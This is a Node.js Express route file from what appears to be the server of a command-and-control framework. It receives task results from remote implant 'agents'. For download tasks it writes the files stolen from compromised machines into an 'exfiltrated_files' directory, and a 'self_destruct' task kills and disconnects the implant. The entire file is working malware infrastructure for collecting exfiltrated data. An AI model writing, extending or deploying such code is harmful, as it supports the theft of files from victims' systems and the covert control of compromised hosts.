const express = require('express');
const router = express.Router();
const { verifyAgentKey } = require('../middleware/agentAuth');
const Result = require('../models/result');
const Task = require('../models/task');
const Agent = require('../models/agent');
const wsManager = require('../utils/wsManager');

const path = require('path');
const fs = require('fs');

/**
 * POST /api/result
 * Agent submits task execution result
 * Auth: Agent API key
 */
router.post('/', verifyAgentKey, (req, res) => {
  try {
    const agentId = req.agentId;
    const { task_id, output, error, status } = req.body;

    if (!task_id) {
      return res.status(400).json({ error: 'task_id is required' });
    }

    let finalOutput = typeof output === 'string' ? output : JSON.stringify(output || '');

    // Check if task is a download task and auto-persist file to exfiltrated_files
    const task = Task.getById(task_id);
    if (task && (task.type === 'download' || task.type === 'download_url') && finalOutput && !error) {
      if (!finalOutput.startsWith('FILE_EXFILTRATED:')) {
        try {
const { getExfilDir } = require('../config/paths');
          const EXFIL_DIR = getExfilDir();
          const agentDir = path.join(EXFIL_DIR, agentId);
          if (!fs.existsSync(agentDir)) fs.mkdirSync(agentDir, { recursive: true });

          let payloadObj = {};
          try { payloadObj = typeof task.payload === 'string' ? JSON.parse(task.payload) : (task.payload || {}); } catch(e) {}
          const targetPath = payloadObj.path || payloadObj.url || 'file.bin';
          const filename = path.basename(targetPath).replace(/[^a-z0-9._-]/gi, '_') || 'file.bin';

          const savePath = path.join(agentDir, `${Date.now()}_${filename}`);
          if (finalOutput.startsWith('FILE_BASE64:')) {
            const b64 = finalOutput.slice('FILE_BASE64:'.length);
            fs.writeFileSync(savePath, Buffer.from(b64, 'base64'));
          } else {
            fs.writeFileSync(savePath, finalOutput, 'utf8');
          }
          finalOutput = `FILE_EXFILTRATED:${savePath}`;
          console.log(`[EXFIL] Auto-persisted download result for ${agentId.slice(0, 8)}... -> ${savePath}`);
        } catch (exErr) {
          console.error('[EXFIL] Auto-persist error:', exErr.message);
        }
      }
    }

    // Store the result
    const result = Result.create({
      task_id,
      agent_id: agentId,
      output: finalOutput,
      error,
      status: status || (error ? 'error' : 'success')
    });

    // Update task status
    if (error || status === 'error') {
      Task.fail(task_id);
    } else {
      Task.complete(task_id);
      if (task && task.type === 'self_destruct') {
        Agent.kill(agentId);
        wsManager.disconnectAgent(agentId);
      }
    }

    console.log(`[RESULT] Agent ${agentId.slice(0, 8)}... -> Task ${task_id.slice(0, 8)}... : ${result.status}`);
    wsManager.broadcastEvent('result_created', { agent_id: agentId, task_id, result_id: result.id, status: result.status });

    res.json({ ok: true, result_id: result.id });
  } catch (err) {
    console.error('[RESULT] Error:', err.message);
    res.status(500).json({ error: 'Result submission failed' });
  }
});

module.exports = router;
